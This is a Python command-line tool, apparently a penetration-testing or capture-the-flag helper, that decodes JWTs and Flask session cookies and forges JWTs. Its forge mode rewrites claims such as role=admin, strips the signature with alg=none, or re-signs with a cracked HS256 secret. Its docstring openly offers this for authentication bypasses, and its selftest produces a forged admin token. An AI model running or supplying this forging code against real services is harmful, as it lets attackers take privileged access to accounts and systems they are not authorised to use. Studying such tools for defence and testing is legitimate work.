#!/usr/bin/env python3
"""Decode/forge JWTs and decode session cookies. Stdlib only, no network.

  python3 jwtcookie.py jwt   <token>                 # show header + payload
  python3 jwtcookie.py forge <token> --set role=admin [--alg none]
  python3 jwtcookie.py cookie <value>                # flask / base64 cookie
  python3 jwtcookie.py --selftest

forge does NOT sign HS256 (no secret here). Use it for alg=none bypasses, or to
build a payload you then sign with a cracked secret elsewhere.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import zlib


def b64url_dec(s):
    if isinstance(s, str):
        s = s.encode()
    return base64.urlsafe_b64decode(s + b"=" * (-len(s) % 4))


def b64url_enc(b):
    if isinstance(b, str):
        b = b.encode()
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _pretty(raw):
    try:
        return json.dumps(json.loads(raw), indent=2)
    except Exception:
        return raw.decode("utf-8", "replace")


def show_jwt(token):
    parts = token.split(".")
    if len(parts) < 2:
        print("not a JWT (need at least header.payload)", file=sys.stderr)
        sys.exit(2)
    print("# header")
    print(_pretty(b64url_dec(parts[0])))
    print("# payload")
    print(_pretty(b64url_dec(parts[1])))
    print(f"# signature present: {len(parts) > 2 and bool(parts[2])}")


def forge(token, sets, alg, secret):
    parts = token.split(".")
    try:
        header = json.loads(b64url_dec(parts[0]))
    except Exception:
        header = {"typ": "JWT"}
    payload = json.loads(b64url_dec(parts[1])) if len(parts) > 1 else {}
    for kv in sets:
        k, _, v = kv.partition("=")
        try:
            v = json.loads(v)  # so role=true / id=2 become real types
        except Exception:
            pass
        payload[k] = v
    header["alg"] = alg
    h = b64url_enc(json.dumps(header, separators=(",", ":")))
    p = b64url_enc(json.dumps(payload, separators=(",", ":")))
    signing_input = f"{h}.{p}".encode()
    if alg.lower() == "none":
        sig = ""
    elif alg.upper() == "HS256" and secret is not None:
        sig = b64url_enc(hmac.new(secret.encode(), signing_input, hashlib.sha256).digest())
    else:
        print(f"cannot sign alg={alg} without a secret; use --alg none or pass --secret for HS256",
              file=sys.stderr)
        sys.exit(2)
    print(f"{h}.{p}.{sig}")


def show_cookie(value):
    # Flask: optional leading '.' means zlib-compressed; payload is the first
    # dot-separated segment, followed by timestamp and signature.
    compressed = value.startswith(".")
    body = value[1:] if compressed else value
    seg = body.split(".")[0]
    try:
        raw = b64url_dec(seg)
        if compressed:
            raw = zlib.decompress(raw)
    except Exception as e:
        print(f"could not decode cookie ({e}); try the raw base64 or check you copied the whole value",
              file=sys.stderr)
        sys.exit(2)
    print(f"# first segment (compressed={compressed})")
    print(_pretty(raw))


def _selftest():
    # round-trip base64url
    assert b64url_dec(b64url_enc(b"hi?>")) == b"hi?>"
    tok = (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
        ".eyJ1c2VyIjoiYm9iIiwicm9sZSI6InVzZXIifQ.sig"
    )
    assert json.loads(b64url_dec(tok.split(".")[1]))["role"] == "user"
    # forge alg=none flips role, drops sig
    import io
    from contextlib import redirect_stdout
    buf = io.StringIO()
    with redirect_stdout(buf):
        forge(tok, ["role=admin"], "none", None)
    out = buf.getvalue().strip()
    h, p, s = out.split(".")
    assert json.loads(b64url_dec(h))["alg"] == "none"
    assert json.loads(b64url_dec(p))["role"] == "admin"
    assert s == ""
    # HS256 sign is verifiable
    buf = io.StringIO()
    with redirect_stdout(buf):
        forge(tok, [], "HS256", "secret")
    h, p, s = buf.getvalue().strip().split(".")
    expect = b64url_enc(hmac.new(b"secret", f"{h}.{p}".encode(), hashlib.sha256).digest())
    assert s == expect
    print("jwtcookie selftest OK")


def main():
    ap = argparse.ArgumentParser(description="decode/forge JWTs and session cookies")
    sub = ap.add_subparsers(dest="cmd")
    a = sub.add_parser("jwt"); a.add_argument("token")
    f = sub.add_parser("forge"); f.add_argument("token")
    f.add_argument("--set", action="append", default=[], metavar="k=v")
    f.add_argument("--alg", default="none")
    f.add_argument("--secret", default=None)
    c = sub.add_parser("cookie"); c.add_argument("value")
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()
    if args.selftest:
        _selftest(); return
    if args.cmd == "jwt":
        show_jwt(args.token)
    elif args.cmd == "forge":
        forge(args.token, args.set, args.alg, args.secret)
    elif args.cmd == "cookie":
        show_cookie(args.value)
    else:
        ap.print_help()


if __name__ == "__main__":
    main()
